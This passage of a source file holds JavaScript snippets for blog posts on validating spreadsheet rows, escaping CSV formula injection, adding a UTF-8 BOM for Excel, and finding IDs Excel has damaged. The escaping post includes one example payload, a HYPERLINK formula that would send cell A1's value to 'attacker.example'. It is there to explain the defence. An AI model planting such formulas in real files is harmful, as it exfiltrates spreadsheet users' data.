      const shown = ranges.slice(0, maxRanges);
      const address = ({ from, to }) =>
        from === to ? `${letter}${from}` : `${letter}${from}:${letter}${to}`;
      let where = shown.map(address).join(", ");
      const listed = shown.reduce((sum, { from, to }) => sum + to - from + 1, 0);
      if (g.rows.length > listed) where += ` and ${g.rows.length - listed} more cells`;
      const details = [];
      if (g.rows.length > 1) details.push(`${g.rows.length} cells`);
      if (g.value !== "") {
        const example = g.rows.length > 1
          ? `${g.cell} is ${quoteValue(g.value)}`
          : quoteValue(g.value);
        details.push(g.note ? `${example}, ${g.note}` : example);
      }
      const extra = details.length ? ` (${details.join("; ")})` : "";
      return `${g.label} ${g.message}: ${where}${extra}`;
    });
}'''

ERR_USE = r'''// The rows your CSV or Excel parser returned, one array per row, blank rows kept.
const rows = [
  ["Name", "Email", "Signup date", "Seats"],
  ["Yui Tanaka", "yui@example.jp", "2026-01-05", "3"],
  ["Ken Mori", "ken@example", "2026-02-31", "2"],
  ["", "ana@example.com", "2026-03-01", "0"],
  ["Ana Silva", "Ana@Example.com", "31/03/2026", "1.5"],
  [],
  ["Lee Chen", "lee@example.com", "", ""],
  ["Bo Berg", "bo@example.com", "2026-13-01", "12000"],
];
// From your column mapping step: the field "email" is in index 1 of each row.
const columns = { name: 0, email: 1, signupDate: 2, seats: 3 };

const result = validateRows(rows, 0, columns, FIELDS);
const lines = [...result.fileErrors, ...summarizeErrors(result.errors)];
if (result.moreErrors) {
  const n = result.moreErrors;
  lines.push(`${n} more ${n === 1 ? "problem was" : "problems were"} found but not listed.`);
}
// result.valid: [{ rowNumber: 2, data: {...} }, { rowNumber: 7, data: {...} }]
// Show `lines` as plain text (for example with textContent): they contain
// text from the user's file.'''

ERR_LINES = r'''Email is not an email address: B3 ("ken@example")
Signup date is not a real date: C3, C8 (2 cells; C3 is "2026-02-31")
Name is empty: A4
Seats must be between 1 and 10,000: D4, D8 (2 cells; D4 is "0")
Email is a duplicate: B5 ("Ana@Example.com", first seen in B4)
Signup date is not a date in the form YYYY-MM-DD: C5 ("31/03/2026")
Seats is not a whole number: D5 ("1.5")'''


ERR_SHEETJS = r'''// With SheetJS: rows and origin from one worksheet.
const range = XLSX.utils.decode_range(sheet["!ref"]);
const rows = XLSX.utils.sheet_to_json(sheet, { header: 1, blankrows: true });
const origin = { row: range.s.r, col: range.s.c }; // B3 -> { row: 2, col: 1 }
const result = validateRows(rows, 0, columns, FIELDS, { origin });'''

ERR_CELLS = r'''// For a grid: the messages for each cell, by address. Mark these cells.
// Errors past maxErrors are not here: raise it if every bad cell must show.
const messagesByCell = new Map();
for (const e of result.errors) {
  const text = `${e.label} ${e.message}${e.note ? ` (${e.note})` : ""}`;
  messagesByCell.set(e.cell, [...(messagesByCell.get(e.cell) ?? []), text]);
}
messagesByCell.get("B5"); // ['Email is a duplicate (first seen in B4)']
messagesByCell.has("A2"); // false'''

# --- blog/escape-csv-formula-injection-javascript ---
FI_PROBLEM = r'''// A naive export: each value goes into the file as the user typed it.
const rows = [["Name", "Note"], ["Ana", "=1+2"]];
const csv = rows.map((row) => row.join(",")).join("\r\n");
// Name,Note
// Ana,=1+2
'''

FI_ESCAPE = r'''// First characters that make a spreadsheet read a cell as a formula,
// from OWASP's list: = + - @, tab and carriage return.
const FORMULA_START = /^[=+\-@\t\r]/;

// Puts a single quote in front of text that could be read as a formula.
// Text that already starts with a quote gets one too, so that
// unescapeFormula (step 3) can always undo this exactly.
function escapeFormula(text) {
  return FORMULA_START.test(text) || text.startsWith("'") ? "'" + text : text;
}
'''

FI_CSV = r'''// One value to one CSV field. Strings are escaped. Finite numbers are
// written as JavaScript prints them, so -5 stays a number. Anything else
// throws: convert dates and booleans to text yourself, in the format
// your users expect.
function csvField(value) {
  let text;
  if (value === null || value === undefined) text = "";
  else if (typeof value === "string") text = escapeFormula(value);
  else if (typeof value === "number" && Number.isFinite(value)) text = String(value);
  else throw new TypeError("Cannot write a value of type " + typeof value + " to CSV");
  // Quote every field and double the quotes inside it, so a separator,
  // quote or line break in the value cannot start a new cell.
  return '"' + text.replaceAll('"', '""') + '"';
}

function toCsv(rows, separator = ",") {
  if (![",", ";", "\t", "|"].includes(separator)) throw new RangeError("Use , ; tab or |");
  // Every row ends with CRLF, so no rows give an empty file.
  return rows.map((row) => row.map(csvField).join(separator) + "\r\n").join("");
}
'''

FI_EXAMPLE = r'''const rows = [
  ["Name", "Note", "Balance"],
  ["Ana", "=1+2", -5],
  ["Ben", "+81 3 1234 5678", 12.5],
  ["Cy", 'Said "hi", then left', null],
];
console.log(toCsv(rows));
// "Name","Note","Balance"
// "Ana","'=1+2","-5"
// "Ben","'+81 3 1234 5678","12.5"
// "Cy","Said ""hi"", then left",""
'''

FI_AMOUNT = r'''// For numeric columns only. Amounts often arrive as strings, for example
// from a DECIMAL column. Convert one only when it is a finite number that
// prints back as the same text, so no digits are lost; otherwise keep the
// string (it is then escaped like any other text).
function asNumber(text) {
  const n = Number(text);
  return Number.isFinite(n) && String(n) === text ? n : text;
}

asNumber("-12.5");                // -12.5
asNumber("-12.50");               // "-12.50" (would print as -12.5)
asNumber("12345678901234567890"); // "12345678901234567890" (too many digits)
asNumber("Infinity");             // "Infinity" (not finite)
'''

FI_UNESCAPE = r'''// Undoes escapeFormula. Use it only on files your own toCsv wrote:
// in other files, a leading quote may be part of the data.
function unescapeFormula(text) {
  const rest = text.slice(1);
  return text.startsWith("'") && (FORMULA_START.test(rest) || rest.startsWith("'")) ? rest : text;
}
'''

FI_SHEETJS = r'''import * as XLSX from "xlsx";

const csv = 'Note\r\n=1+2\r\n"=1+2"\r\n"\'=1+2"\r\n';
const sheet = XLSX.read(csv, { type: "string" }).Sheets.Sheet1;
sheet.A2.f; // "1+2": read as a formula
sheet.A3.f; // "1+2": the quotes did not change that
sheet.A4;   // { t: "s", v: "'=1+2" }: text, no formula
'''

FI_LO_CMD = r'''# Open export.csv the way LibreOffice Calc does with "Evaluate formulas"
# on, and save the result as export.xlsx so you can inspect the cells.
soffice --headless --infilter="CSV:44,34,76,1" --convert-to xlsx export.csv
'''

FI_PAYLOAD = r'''// A note a user could type into your app. Opened as a formula, the cell
// shows a "Details" link whose address carries the value of cell A1.
const note = '=HYPERLINK("https://attacker.example/?d="&A1,"Details")';
'''

FI_DOWNLOAD = r'''// Browser only: save the text from toCsv as a file.
function downloadCsv(csv, filename) {
  const blob = new Blob([csv], { type: "text/csv;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  const link = document.createElement("a");
  link.href = url;
  link.download = filename;
  link.click();
  // Release the blob after the click has started the download.
  setTimeout(() => URL.revokeObjectURL(url), 0);
}

downloadCsv(toCsv(rows), "export.csv");
'''

XL_MOJIBAKE = r'''// "Café" saved as UTF-8 is the bytes 43 61 66 C3 A9. A program that reads
// them as Windows-1252, a legacy Western encoding, turns the two bytes
// of the accented letter into two characters.
const bytes = new TextEncoder().encode("Caf\u00e9");
new TextDecoder("windows-1252").decode(bytes); // "Caf\u00c3\u00a9" (shows as CafÃ©)
'''

XL_BOM = r'''// The byte order mark (BOM): the character U+FEFF at the very start of the
// text. In UTF-8 it is written as the three bytes EF BB BF.
const BOM = "\ufeff";

// Browser only: save CSV text as a UTF-8 file that starts with a BOM.
// csv: the text from your CSV writer, without a BOM.
function downloadCsvForExcel(csv, filename) {
  // A second BOM would become an invisible character in the first header.
  if (csv.startsWith(BOM)) throw new Error("csv already starts with a BOM");
  const blob = new Blob([BOM + csv], { type: "text/csv;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  const link = document.createElement("a");
  link.href = url;
  link.download = filename;
  link.click();
  // Release the blob later, when the browser has had time to read it.
  setTimeout(() => URL.revokeObjectURL(url), 10_000);
}
'''

XL_NODE = r'''// Node: writeFileSync writes a string as UTF-8, so the BOM becomes EF BB BF.
// BOM is the constant above; csv is the text from your CSV writer.
import { writeFileSync } from "node:fs";

writeFileSync("export.csv", BOM + csv);
'''

XL_STRIP = r'''import { readFileSync } from "node:fs";

// readFileSync(path, "utf8") keeps the BOM, so the first header would be
// "\ufeffCode", which is not equal to "Code". Remove it before parsing.
const stripBom = (text) => (text.startsWith(BOM) ? text.slice(1) : text);

const text = stripBom(readFileSync("export.csv", "utf8"));
'''

XL_CHECK = r'''const isNumberText = (text) => /^[+-]?\d+(\.\d+)?$/.test(text);
const wholeDigits = (text) => text.replace(/^[+-]?0*/, "").split(".")[0].length;
// Zeros at either end only set the size of a number, so they are not significant.
const significantDigits = (text) => text.replace(/[+.-]/g, "").replace(/^0+|0+$/g, "").length;

const MONTH = "(jan(uary)?|feb(ruary)?|mar(ch)?|apr(il)?|may|june?|july?|aug(ust)?" +
  "|sep(t(ember)?)?|oct(ober)?|nov(ember)?|dec(ember)?)";
const DATE_SHAPES = [
  new RegExp(`^${MONTH}[ ./-]?\\d{1,4}(,? \\d{4})?$`, "i"), // SEPT2, Mar-2026, Mar 5, 2026
  new RegExp(`^\\d{1,4}[ ./-]?${MONTH}([ ./-]?\\d{1,4})?$`, "i"), // 2-Dec, 3MAR26
  /^\d{1,2}[/-](\d{1,2}([/-]\d{1,4})?|\d{4})$/, // 12/2, 11-53, 1-2-3, 12/2026
  /^\d{4}[/-]\d{1,2}([/-]\d{1,2})?$/, // 2026-12, 2026-12-16
];

const EXCEL_CHANGES = [
  { change: "loses its leading zeros", test: (t) => /^[+-]?0\d+(\.\d+)?$/.test(t) },
  { change: "loses its plus sign", test: (t) => isNumberText(t) && t.startsWith("+") },
  { change: "keeps only 15 significant digits", test: (t) => isNumberText(t) && significantDigits(t) > 15 },
  {
    change: "is shown in scientific notation",
    test: (t) => isNumberText(t) && wholeDigits(t) >= 12 && significantDigits(t) <= 15,
  },
  { change: "becomes a number in scientific notation", test: (t) => /^[+-]?\d+(\.\d+)?E[+-]?\d+$/i.test(t) },
  { change: "may become a date", test: (t) => DATE_SHAPES.some((shape) => shape.test(t)) },
];

// Every way Excel may change this text when it opens the CSV ([] if none).
function excelChanges(text) {
  return EXCEL_CHANGES.filter((rule) => rule.test(text)).map((rule) => rule.change);
}

// rows: arrays of cells, header row first (the header is checked too).
// skipColumns: header names to leave out, such as columns of real dates.
// Checks strings and whole numbers (number or BigInt), because a CSV holds
// both as plain digits. Returns one entry per cell Excel may change: row is the
// row number a spreadsheet shows; column is the header text (undefined
// for cells to the right of the last header).
function findExcelChanges(rows, skipColumns = []) {
  const found = [];
  rows.forEach((row, r) => {
    row.forEach((cell, c) => {
      const column = rows[0][c];
      const checked = typeof cell === "string" || typeof cell === "bigint" || Number.isInteger(cell);
      if (!checked || skipColumns.includes(column)) return;
      const value = String(cell);
      const changes = excelChanges(value);
      if (changes.length) found.push({ row: r + 1, column, value, changes });
    });
  });
  return found;
}
'''

XL_EXAMPLE = r'''const rows = [
  ["Code", "Tracking", "Part", "Shipped", "Qty"],
  ["00123", "12345678901234567890", "12E3", "2026-12-16", 5],
  ["123", "0.5", "SEPT2", "2026-12-17", 0],
];
const found = findExcelChanges(rows, ["Shipped"]);
// [
//   { row: 2, column: "Code", value: "00123", changes: ["loses its leading zeros"] },
//   { row: 2, column: "Tracking", value: "12345678901234567890", changes: ["keeps only 15 significant digits"] },
//   { row: 2, column: "Part", value: "12E3", changes: ["becomes a number in scientific notation"] },
//   { row: 3, column: "Part", value: "SEPT2", changes: ["may become a date"] }
// ]

const columns = [...new Set(found.map((item) => item.column))];
// ["Code", "Tracking", "Part"]
'''

XL_XLSX = r'''// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz
import * as XLSX from "xlsx";

function toText(value, column, rowNumber) {
  if (value === null || value === undefined || typeof value === "string") return value;
  if (typeof value === "bigint" || Number.isSafeInteger(value)) return String(value);
  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);
  // Dates and booleans have no single right text, and an integer above
  // Number.MAX_SAFE_INTEGER may already have lost digits.
  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);
}

// rows: arrays of cells, header row first. textColumns: header names whose
// values must stay exactly as written, such as codes and IDs.
function toXlsx(rows, textColumns) {
  const header = rows[0] ?? [];
  const indexes = textColumns.map((name) => {
    const index = header.indexOf(name);
    if (index === -1) throw new Error("No column named " + name);
    if (index !== header.lastIndexOf(name)) throw new Error("More than one column named " + name);
    return index;
  });
  const prepared = rows.map((row, r) =>
    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),
  );
  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells
  for (const c of indexes) {
    for (let r = 1; r < rows.length; r++) {
      const cell = sheet[XLSX.utils.encode_cell({ r, c })];
      // "@" is Excel's Text format: a value typed here later stays text too.
      if (cell) cell.z = "@";
    }
  }
  const workbook = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(workbook, sheet, "Export");
  return workbook;
}

// Browser: this starts a download.
XLSX.writeFile(toXlsx(rows, ["Code", "Tracking", "Part"]), "export.xlsx");
'''

XL_XLSX_NODE = r'''import { writeFileSync } from "node:fs";

const workbook = toXlsx(rows, ["Code", "Tracking", "Part"]);
writeFileSync("export.xlsx", XLSX.write(workbook, { type: "buffer", bookType: "xlsx" }));
'''

# --- blog/find-ids-damaged-by-excel-javascript ---

DI_PROBLEM = r'''import * as XLSX from "xlsx";

const csv = "Code\n4.90123E+12\n00123\n";

const converted = XLSX.read(csv, { type: "string" });
XLSX.utils.sheet_to_json(converted.Sheets.Sheet1, { header: 1 });
// [["Code"], [4901230000000], [123]]

const asText = XLSX.read(csv, { type: "string", raw: true });
XLSX.utils.sheet_to_json(asText.Sheets.Sheet1, { header: 1 });
// [["Code"], ["4.90123E+12"], ["00123"]]
'''

DI_READ = r'''import * as XLSX from "xlsx";

// The text to check for one cell.
function idText(cell) {
  // A date as displayed, such as "2-Sep". SheetJS gives no text for some formats.
  if (cell.t === "d") return cell.w ?? "(date)";
  if (cell.t === "e") return cell.w ?? "#ERROR"; // #N/A, whose stored value is 42
  if (cell.t !== "n") return String(cell.v).trim();
  // A format such as 00000 displays the number 123 as "00123". Keep those zeros.
  if (/^0\d+$/.test(cell.w) && Number(cell.w) === cell.v) return cell.w;
  return String(cell.v); // the stored number, not the displayed 4.90123E+12
}

// data: an ArrayBuffer or Uint8Array with an .xlsx or .csv file.
// Reads one column of the first sheet and skips its empty cells.
// header: the exact column name. headerRow: the row number Excel shows.
function readIdColumn(data, header, headerRow = 1) {
  // raw: keep CSV cells as text. codepage 65001: read CSV as UTF-8.
  // cellDates: mark date cells in .xlsx as "d".
  const workbook = XLSX.read(data, { raw: true, codepage: 65001, cellDates: true });
  const sheet = workbook.Sheets[workbook.SheetNames[0]];
  if (!sheet["!ref"]) throw new Error("The first sheet is empty");
  const { e: end } = XLSX.utils.decode_range(sheet["!ref"]);
  const cellAt = (r, c) => sheet[XLSX.utils.encode_cell({ r, c })];

  let column = 0;
  while (column <= end.c && String(cellAt(headerRow - 1, column)?.v).trim() !== header) column++;
  if (column > end.c) throw new Error("No column named " + header);

  const cells = [];
  // SheetJS counts rows from 0, so headerRow is the first row below the header.
  for (let r = headerRow; r <= end.r; r++) {
    const cell = cellAt(r, column);
    const text = cell && cell.v !== undefined ? idText(cell) : "";
    if (text) cells.push({ row: r + 1, text, isDate: cell.t === "d" });
  }
  return cells;
}
'''

DI_FIND = r'''const SCIENTIFIC = /^\d(?:[.,](\d{1,20}))?E[+-]\d{2,3}$/i; // 4.90123E+12 or 4,90123E+12
const SIX_THEN_ZEROS = /^[1-9]\d{5}0{6,}$/; // 4901230000000: 4.90123E+12 saved again
const ENDS_IN_ZEROS = /^0*[1-9]\d{14}0+$/; // 16 or more digits, zeros after the 15th
const MONTH = "(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)";
const DATE_TEXT = new RegExp(
  `^(\\d{1,2}-${MONTH}(-\\d{2,4})?|${MONTH}-\\d{2}` +
  "|\\d{1,2}/\\d{1,2}/(\\d{2}|\\d{4})|\\d{1,2}\\.\\d{1,2}\\.\\d{4}|\\d{1,2}-\\d{1,2}-\\d{4}|\\d{4}[/-]\\d{1,2}[/-]\\d{1,2})$", "i",
); // 2-Sep, 2-Sep-26, Sep-26, 9/2/2026, 02.09.2026, 02-09-2026, 2026-09-02, 2026/9/2

// The number Excel makes of an ID: no leading zeros, and zeros after the
// 15th digit. Returns null for IDs that Excel does not read as a number.
function asExcelNumber(id) {
  if (/^\d+$/.test(id)) {
    const digits = id.replace(/^0+/, "");
    return Number(digits.slice(0, 15).padEnd(digits.length, "0"));
  }
  const number = /^\d+(\.\d+)?E[+-]?\d+$/i.test(id) ? Number(id) : NaN; // 12E3
  return Number.isFinite(number) ? number : null;
}

// The date Excel makes of SEPT2, MAR-1 or MARCH1: "2-sep", "1-mar". Otherwise null.
const MONTH_CODE = /^(Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|June?|July?|Aug(?:ust)?|Sept?(?:ember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)-?(\d{1,2})$/i;
function asExcelDate(id) {
  const [, month, day] = MONTH_CODE.exec(id) ?? [];
  return day >= 1 && day <= 31 ? `${Number(day)}-${month.slice(0, 3).toLowerCase()}` : null;
}

// cells: [{ row, text, isDate }]. Pass at least one option if you can:
//   length: the number of digits, if every ID has the same number of them.
//   knownIds: the IDs you already store, as strings.
// Returns the suspicious cells. candidates: the IDs each one may have been.
// With knownIds, only stored IDs are suggested, even if you also pass length.
function findDamagedIds(cells, { length = 0, knownIds = [] } = {}) {
  const known = new Set(knownIds.map(String));
  const idsByNumber = new Map();
  const idsByDate = new Map();
  for (const id of known) {
    const date = asExcelDate(id);
    if (date) idsByDate.set(date, [...(idsByDate.get(date) ?? []), id]);
    const number = asExcelNumber(id);
    if (number === null) continue;
    if (!idsByNumber.has(number)) idsByNumber.set(number, []);
    idsByNumber.get(number).push(id);
  }

  // Known IDs by how they look in scientific notation. Each number of decimals
  // gets its own index, built the first time a cell needs it.
  const indexes = new Map();
  function idsShownAs(number, decimals) {
    if (!indexes.has(decimals)) {
      const index = new Map();
      for (const [idNumber, ids] of idsByNumber) {
        const shown = idNumber.toExponential(decimals);
        if (!index.has(shown)) index.set(shown, []);
        for (const id of ids) index.get(shown).push(id);
      }
      indexes.set(decimals, index);
    }
    return indexes.get(decimals).get(number.toExponential(decimals)) ?? [];
  }

  // 4.9E+12 may be 4.90000E+12 without its zeros, or any ID rounded to 4.9.
  // List the first kind first.
  function closestFirst(number, decimals) {
    const all = idsShownAs(number, decimals);
    return decimals < 5 ? [...new Set([...idsShownAs(number, 5), ...all])] : all;
  }

  // Known IDs that would look like this text after Excel converted them.
  function matchesFor(text) {
    const scientific = SCIENTIFIC.exec(text);
    if (scientific) return closestFirst(Number(text.replace(",", ".")), (scientific[1] ?? "").length);
    if (SIX_THEN_ZEROS.test(text)) {
      // 4901200000000 was 4.9012E+12: as many decimals as digits are left, minus one.
      return closestFirst(Number(text), text.replace(/0+$/, "").length - 1);
    }
    return idsByNumber.get(asExcelNumber(text)) ?? [];
  }

  const matches = new Map(); // so that a repeated text is looked up once
  const found = [];
  for (const { row, text, isDate = false } of cells) {
    const onlyDigits = /^\d+$/.test(text);
    // False for "00123" or 17 digits without zeros at the end: Excel would have changed them.
    const mayBeConverted = onlyDigits && String(asExcelNumber(text)) === text;
    let problem = null;
    let candidates = [];
    if (isDate || DATE_TEXT.test(text)) {
      problem = "date";
      candidates = [...(known.has(text) ? [text] : []), ...(idsByDate.get(text.toLowerCase()) ?? [])];
    } else {
      if (!matches.has(text)) matches.set(text, matchesFor(text));
      candidates = matches.get(text);
      if (SCIENTIFIC.test(text)) problem = "scientific notation";
      else if (SIX_THEN_ZEROS.test(text)) problem = "zeros after digit 6";
      else if (ENDS_IN_ZEROS.test(text)) problem = "zeros after digit 15";
      else if (onlyDigits && text.length < length) problem = "too short";
      else if (mayBeConverted && candidates.some((id) => /^0\d/.test(id) && id.length > text.length)) problem = "too short";
      else if (mayBeConverted && candidates.some((id) => id !== text)) problem = "code read as a number"; // 123E5
    }
    // Not damaged: the text is an ID you store and fits no other one.
    if (known.has(text) && candidates.every((id) => id === text)) continue;
    // Without stored IDs, a fixed length is enough to put the zeros back.
    if (problem === "too short" && known.size === 0) candidates = [text.padStart(length, "0")];
    if (problem) found.push({ row, text, problem, candidates });
  }
  return found;
}
'''

DI_EXAMPLE = r'''const csv = [
  "Code", "4.90123E+12", "4512345678906", "123", "12345678901234500000", "2-Sep", "1.23E+07",
].join("\n");
const cells = readIdColumn(new TextEncoder().encode(csv), "Code");

const knownIds = [
  "4901234567894", "4901229999990", "4512345678906", "00123", "12345678901234567890", "SEPT2", "123E5",
];
findDamagedIds(cells, { knownIds });
// [
//   { row: 2, text: "4.90123E+12", problem: "scientific notation", candidates: ["4901234567894", "4901229999990"] },
//   { row: 4, text: "123", problem: "too short", candidates: ["00123"] },
//   { row: 5, text: "12345678901234500000", problem: "zeros after digit 15", candidates: ["12345678901234567890"] },
//   { row: 6, text: "2-Sep", problem: "date", candidates: ["SEPT2"] },
//   { row: 7, text: "1.23E+07", problem: "scientific notation", candidates: ["123E5"] }
// ]
'''

DI_LENGTH = r'''const zipCells = [{ row: 2, text: "501" }, { row: 3, text: "10001" }];
findDamagedIds(zipCells, { length: 5 });
// [{ row: 2, text: "501", problem: "too short", candidates: ["00501"] }]
'''
